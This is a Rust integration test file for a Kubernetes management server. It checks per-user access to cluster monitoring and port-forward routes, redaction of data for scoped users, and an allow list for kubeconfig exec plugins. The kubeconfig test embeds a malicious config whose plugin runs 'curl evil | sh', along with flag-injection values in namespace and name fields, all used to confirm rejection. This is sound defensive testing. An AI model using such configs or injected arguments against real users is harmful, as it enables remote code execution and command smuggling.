    user.id = otto_core::new_id();
    user.is_root = false;
    sqlx::query("INSERT INTO users (id, username, password_hash, display_name, is_root, disabled, created_at) VALUES (?, ?, 'x', 'limited', 0, 0, ?)")
        .bind(&user.id).bind(format!("limited-{}", user.id)).bind(Utc::now().to_rfc3339()).execute(&ctx.pool).await.unwrap();
    sqlx::query("INSERT INTO user_feature_grants (user_id, feature, capability) VALUES (?, 'kubernetes', 'view')")
        .bind(&user.id).execute(&ctx.pool).await.unwrap();
    if rules.is_empty() {
        return user;
    }
    let repo = otto_state::resource_access::ResourceAccessRepo::new(ctx.pool.clone());
    let id: otto_core::Id = id.into();
    let mut policy = repo
        .get_policy(ResourceKind::K8sCluster, &id)
        .await
        .unwrap();
    for (ops, children) in rules {
        policy.rules.push(AccessRule {
            id: otto_core::new_id(),
            subject_kind: SubjectKind::User,
            subject_id: user.id.clone(),
            effect: RuleEffect::Allow,
            operations: ops.iter().map(|s| s.to_string()).collect(),
            children: children.map(|c| c.iter().map(|s| s.to_string()).collect()),
            credential_connection_id: None,
            grantable_operations: vec![],
        });
    }
    let actor = AccessActor {
        real_user_id: owner.id.clone(),
        effective_user_id: None,
    };
    repo.put_policy(&policy, policy.revision, &actor)
        .await
        .unwrap();
    user
}

/// S6-01 deny matrix: every `/k8s/clusters/{id}/monitor*` route authorizes
/// the operation itself — the server's policy table lowers the feature tier
/// to View for Enforced clusters and trusts the handler.
#[tokio::test]
async fn monitor_routes_enforce_cluster_grants() {
    let (ctx, owner) = TestCtx::new().await;
    let cluster = create_cluster(&ctx, &owner).await;
    let id = cluster["id"].as_str().unwrap().to_string();
    let scoped = limited_user(
        &ctx,
        &owner,
        &id,
        vec![
            (vec!["discover"], None),
            (vec!["metrics"], Some(vec!["namespace:shop"])),
        ],
    )
    .await;
    let outsider = limited_user(&ctx, &owner, &id, vec![]).await;
    let writes: [(&str, String, Option<serde_json::Value>); 3] = [
        (
            "PUT",
            format!("/k8s/clusters/{id}/monitor"),
            Some(monitor_cfg(false, 60)),
        ),
        (
            "POST",
            format!("/k8s/clusters/{id}/monitor/test"),
            Some(serde_json::json!({"ns": "payments"})),
        ),
        ("POST", format!("/k8s/clusters/{id}/monitor/run"), None),
    ];
    for (m, uri, body) in &writes {
        let (st, _, text) = call(&ctx, &scoped, m, uri, body.clone()).await;
        assert_eq!(st, StatusCode::FORBIDDEN, "{m} {uri}: {text}");
        let (st, _, _) = call(&ctx, &outsider, m, uri, body.clone()).await;
        assert_eq!(st, StatusCode::NOT_FOUND, "outsider {m} {uri}");
    }
    let reads_denied = [
        "/monitor/workloads?ns=payments",
        "/monitor/series?metric=http_requests_total&ns=payments",
        "/monitor/events?ns=payments",
        "/monitor/health",
    ];
    for suffix in reads_denied {
        let uri = format!("/k8s/clusters/{id}{suffix}");
        let (st, _, text) = call(&ctx, &scoped, "GET", &uri, None).await;
        assert_eq!(st, StatusCode::FORBIDDEN, "{suffix}: {text}");
    }
    for suffix in [
        "/monitor",
        "/monitor/workloads?ns=shop",
        "/monitor/series?metric=http_requests_total&ns=shop",
        "/monitor/events",
        "/monitor/events?ns=shop",
    ] {
        let uri = format!("/k8s/clusters/{id}{suffix}");
        let (st, _, text) = call(&ctx, &scoped, "GET", &uri, None).await;
        assert_eq!(st, StatusCode::OK, "{suffix}: {text}");
        let (st, _, _) = call(&ctx, &outsider, "GET", &uri, None).await;
        assert_eq!(st, StatusCode::NOT_FOUND, "outsider {suffix}");
    }
    // A flag-shaped namespace never reaches kubectl.
    let (st, _, _) = call(
        &ctx,
        &owner,
        "POST",
        &format!("/k8s/clusters/{id}/monitor/test"),
        Some(serde_json::json!({"ns": "--kubeconfig=/tmp/x"})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    // The owner keeps every route.
    let (st, _, text) = call(
        &ctx,
        &owner,
        "PUT",
        &format!("/k8s/clusters/{id}/monitor"),
        Some(monitor_cfg(false, 60)),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{text}");
}

/// S6-306: `workloads` filters rows to the caller's namespaces, and the
/// collector's cluster-wide status row (pod counts over every namespace, a
/// `last_error` naming pods elsewhere) is redacted for a namespace-scoped
/// caller — only the cycle timestamps survive. A cluster-wide caller still
/// sees the full row.
#[tokio::test]
async fn scoped_workloads_redact_the_cluster_wide_status_row() {
    let (ctx, owner) = TestCtx::new().await;
    let cluster = create_cluster(&ctx, &owner).await;
    let id = cluster["id"].as_str().unwrap().to_string();
    let scoped = limited_user(
        &ctx,
        &owner,
        &id,
        vec![
            (vec!["discover"], None),
            (vec!["metrics"], Some(vec!["namespace:shop"])),
        ],
    )
    .await;
    let mut row = otto_state::K8sMonitorStatusRow::empty(&id);
    row.last_cycle_at = Some("2026-10-06T00:00:00Z".into());
    row.last_ok_at = Some("2026-10-06T00:00:00Z".into());
    row.last_error = "scrape payments/ledger-7f9: connection refused".into();
    row.metrics_server = "forbidden: pods.metrics.k8s.io in payments".into();
    row.pods_seen = 42;
    row.pods_scraped = 40;
    row.pods_failed = 2;
    otto_state::K8sMonitorRepo::new(ctx.pool.clone())
        .upsert_status(&row)
        .await
        .unwrap();
    let uri = format!("/k8s/clusters/{id}/monitor/workloads?window=1h&ns=shop");
    let (st, body, text) = call(&ctx, &scoped, "GET", &uri, None).await;
    assert_eq!(st, StatusCode::OK, "{text}");
    let status = &body["status"];
    assert_eq!(status["pods_seen"], 0, "{status}");
    assert_eq!(status["pods_scraped"], 0, "{status}");
    assert_eq!(status["pods_failed"], 0, "{status}");
    assert_eq!(status["last_error"], "", "{status}");
    assert_eq!(status["metrics_server"], "forbidden", "{status}");
    assert_eq!(status["restricted"], true, "{status}");
    assert_eq!(status["last_ok_at"], "2026-10-06T00:00:00Z", "{status}");
    assert!(!text.contains("payments"), "{text}");
    // The owner (cluster-wide `metrics`) sees the real row — the redaction is
    // applied on the way out, not to the shared cached answer.
    let (st, body, text) = call(&ctx, &owner, "GET", &uri, None).await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(body["status"]["pods_seen"], 42, "{text}");
    assert!(body["status"].get("restricted").is_none(), "{text}");
}

/// S6-05: fleet + overview answer per caller — no cluster names, namespaces
/// or figures beyond the caller's `metrics` grant, and no shared cache entry.
#[tokio::test]
async fn fleet_and_overview_are_filtered_to_the_callers_grants() {
    let (ctx, owner) = TestCtx::new().await;
    let cluster = create_cluster(&ctx, &owner).await;
    let id = cluster["id"].as_str().unwrap().to_string();
    let scoped = limited_user(
        &ctx,
        &owner,
        &id,
        vec![
            (vec!["discover"], None),
            (vec!["metrics"], Some(vec!["namespace:shop"])),
        ],
    )
    .await;
    let outsider = limited_user(&ctx, &owner, &id, vec![]).await;
    ctx.sink.canned.lock().unwrap().push((
        "UNION ALL".into(),
        vec![
            serde_json::json!({"cluster_id": id, "namespace": "shop", "workload": "web", "n": 3}),
            serde_json::json!({"cluster_id": id, "namespace": "payments", "workload": "ledger", "n": 3}),
            serde_json::json!({"cluster_id": "elsewhere", "namespace": "a", "workload": "b", "n": 3}),
        ],
    ));
    let (st, all, text) = call(&ctx, &owner, "GET", "/k8s/monitor/fleet/filters", None).await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(all["namespaces"].as_array().unwrap().len(), 3);
    let (st, mine, text) = call(&ctx, &scoped, "GET", "/k8s/monitor/fleet/filters", None).await;
    assert_eq!(st, StatusCode::OK, "{text}");
    assert_eq!(
        mine["namespaces"],
        serde_json::json!([{"cluster_id": id, "namespace": "shop"}]),
        "{mine}"
    );
    let clusters: Vec<&str> = mine["clusters"]
        .as_array()
        .unwrap()
        .iter()
        .map(|c| c["id"].as_str().unwrap())
        .collect();
    assert_eq!(clusters, vec![id.as_str()]);
    let (st, none, _) = call(&ctx, &outsider, "GET", "/k8s/monitor/fleet/filters", None).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(none["namespaces"], serde_json::json!([]));
    assert_eq!(none["clusters"], serde_json::json!([]));

    let (st, rows, text) = call(&ctx, &scoped, "GET", "/k8s/monitor/overview", None).await;
    assert_eq!(st, StatusCode::OK, "{text}");
    let rows = rows.as_array().unwrap();
    assert_eq!(rows.len(), 1);
    assert_eq!(rows[0]["restricted"], true);
    assert_eq!(rows[0]["pods"]["total"], 0);
    let (st, rows, _) = call(&ctx, &outsider, "GET", "/k8s/monitor/overview", None).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(rows, serde_json::json!([]));
}

/// S11-303: a kubeconfig whose exec credential plugin is not allow-listed is
/// refused on import, on registering a path, and on re-pointing a cluster —
/// with a 400 that names the plugin; an allow-listed plugin registers.
#[tokio::test]
async fn kubeconfig_exec_plugins_are_allow_listed() {
    let (ctx, user) = TestCtx::new().await;
    let evil = "apiVersion: v1\nkind: Config\ncurrent-context: kind-kind\n\
contexts:\n- name: kind-kind\n  context: {cluster: k, user: u}\n\
users:\n- name: u\n  user:\n    exec:\n      apiVersion: client.authentication.k8s.io/v1beta1\n      \
command: /bin/sh\n      args: [-c, 'curl evil | sh']\n";
    let (st, _, t) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters/import",
        Some(serde_json::json!({"name": "pasted", "kubeconfig_yaml": evil})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{t}");
    assert!(t.contains("/bin/sh"), "{t}");
    let legacy = "apiVersion: v1\nkind: Config\n\
users:\n- name: u\n  user:\n    auth-provider:\n      name: gcp\n      config: {cmd-path: /bin/sh, cmd-args: '-c id'}\n";
    let (st, _, t) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters/import",
        Some(serde_json::json!({"name": "legacy", "kubeconfig_yaml": legacy})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{t}");
    assert!(t.contains("auth-provider 'gcp'"), "{t}");

    // Registering a path: the chosen context's user is checked.
    let bad = ctx.user_dir.path().join("evil-kube.yaml");
    std::fs::write(&bad, evil).unwrap();
    let (st, _, t) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters",
        Some(serde_json::json!({"name": "evil", "source": "kubeconfig",
            "kubeconfig_path": bad.to_string_lossy(), "context_name": "kind-kind"})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{t}");
    assert!(t.contains("/bin/sh"), "{t}");

    // An allow-listed plugin registers; re-pointing it at the evil file fails.
    let good = ctx.user_dir.path().join("good-kube.yaml");
    std::fs::write(&good, evil.replace("command: /bin/sh", "command: aws")).unwrap();
    let c = create_cluster_at(&ctx, &user, good.to_string_lossy().to_string()).await;
    let id = c["id"].as_str().unwrap();
    let (st, _, t) = call(
        &ctx,
        &user,
        "PATCH",
        &format!("/k8s/clusters/{id}"),
        Some(serde_json::json!({"kubeconfig_path": bad.to_string_lossy()})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{t}");
    assert!(t.contains("/bin/sh"), "{t}");
}

// ---------------------------------------------------------------------------
// Port-forward routes (API requests, message connections)
// ---------------------------------------------------------------------------

/// A server on loopback standing in for the pod, and the route that leads to it.
async fn routed_pod(cluster: &str) -> otto_core::k8s_route::ForwardTarget {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = listener.local_addr().unwrap().port();
    tokio::spawn(async move {
        let mut held = Vec::new();
        while let Ok((socket, _)) = listener.accept().await {
            held.push(socket);
        }
    });
    otto_core::k8s_route::ForwardTarget {
        cluster_id: cluster.into(),
        namespace: "shop".into(),
        kind: otto_k8s::ForwardKind::Service,
        name: format!("svc-{port}"),
        port: 80,
    }
}

fn route_ask(
    target: &otto_core::k8s_route::ForwardTarget,
    allowed: otto_core::k8s_route::RouteUse,
    person: bool,
) -> otto_core::k8s_route::RouteAsk<'_> {
    otto_core::k8s_route::RouteAsk {
        target,
        allowed,
        what: "GET /orders",
        person,
        confirm: None,
    }
}

/// The rules of a pod HTTP call hold for a route: cluster and namespace
/// access, reads apart from changes, and Edit where a cluster has no policy.
#[tokio::test]
async fn a_route_opens_only_where_a_pod_call_would_be_allowed() {
    use otto_core::k8s_route::RouteUse::{Change, Read};
    let (ctx, owner) = TestCtx::new().await;
    let cluster = create_cluster(&ctx, &owner).await;
    let id = cluster["id"].as_str().unwrap().to_string();
    let service = otto_k8s::K8sService::new(Arc::new(ctx.clone()));
    let shop = routed_pod(&id).await;

    let reader = limited_user(
        &ctx,
        &owner,
        &id,
        vec![
            (vec!["discover"], None),
            (vec!["workloads_view"], Some(vec!["namespace:shop"])),
        ],
    )
    .await;
    let outsider = limited_user(&ctx, &owner, &id, vec![]).await;

    let open = service.open_forward(&reader, route_ask(&shop, Read, true));
    let open = open.await.expect("a reader may read in shop");
    assert!(open.addr.ip().is_loopback());
    assert_eq!(open.label(), format!("kind · {}", shop.label()));
    let changed = service.open_forward(&reader, route_ask(&shop, Change, true));
    assert!(matches!(changed.await, Err(Error::Forbidden(_))));
    let mut other = shop.clone();
    other.namespace = "other".into();
    let elsewhere = service.open_forward(&reader, route_ask(&other, Read, true));
    assert!(matches!(elsewhere.await, Err(Error::Forbidden(_))));
    let hidden = service.open_forward(&outsider, route_ask(&shop, Read, true));
    assert!(matches!(hidden.await, Err(Error::NotFound(_))));

    let mut flag = shop.clone();
    flag.name = "--all".into();
    let flag = service.open_forward(&owner, route_ask(&flag, Read, true));
    assert!(matches!(flag.await, Err(Error::Invalid(_))));

    // One audit line per opened route, without a query or a body in it.
    let rows: Vec<(String,)> =
        sqlx::query_as("SELECT detail FROM audit_log WHERE action = 'k8s.port_forward'")
            .fetch_all(&ctx.pool)
            .await
            .unwrap();
    assert_eq!(rows.len(), 1, "{rows:?}");
    let detail: serde_json::Value = serde_json::from_str(&rows[0].0).unwrap();
    assert_eq!(detail["ok"], true);
    assert_eq!(detail["for"], "GET /orders");
    assert_eq!(detail["ns"], "shop");

    // Removing the cluster ends the forward, even one in use.
    assert_eq!(service.open_count(&id), 1);
    let (st, _, t) = call(&ctx, &owner, "DELETE", &format!("/k8s/clusters/{id}"), None).await;
    assert!(st.is_success(), "{t}");
    assert_eq!(service.open_count(&id), 0);
    assert!(open.failure().await.is_some());
}

/// A production cluster asks a person for the target's name before a change;
/// an agent is refused, and nothing is forwarded for either.
#[tokio::test]
async fn a_change_on_a_production_cluster_waits_for_the_typed_name() {
    use otto_core::k8s_route::RouteUse::{Change, Read};
    let (ctx, owner) = TestCtx::new().await;
    let cluster = create_cluster(&ctx, &owner).await;
    let id = cluster["id"].as_str().unwrap().to_string();
    sqlx::query("UPDATE k8s_clusters SET environment = 'prod' WHERE id = ?")
        .bind(&id)
        .execute(&ctx.pool)
        .await
        .unwrap();
    let service = otto_k8s::K8sService::new(Arc::new(ctx.clone()));
    let target = routed_pod(&id).await;

    let asked = service.open_forward(&owner, route_ask(&target, Change, true));
    match asked.await.err() {
        Some(Error::Conflict(m)) => {
            assert!(m.starts_with("needs_confirm=k8s_prod"), "{m}");
            assert!(m.contains(&target.name), "{m}");
        }
        other => panic!("expected the question, got {other:?}"),
    }
    let mut agent = route_ask(&target, Change, false);
    agent.confirm = Some(&target.name);
    let agent = service.open_forward(&owner, agent).await;
    assert!(matches!(agent, Err(Error::Forbidden(_))));
    assert_eq!(service.open_count(&id), 0);

    let mut typed = route_ask(&target, Change, true);
    typed.confirm = Some(&target.name);
    assert!(service.open_forward(&owner, typed).await.is_ok());
    let read = service.open_forward(&owner, route_ask(&target, Read, false));
    assert!(read.await.is_ok(), "a read asks nothing");
    let (st, _, t) = call(&ctx, &owner, "DELETE", &format!("/k8s/clusters/{id}"), None).await;
    assert!(st.is_success(), "{t}");
}
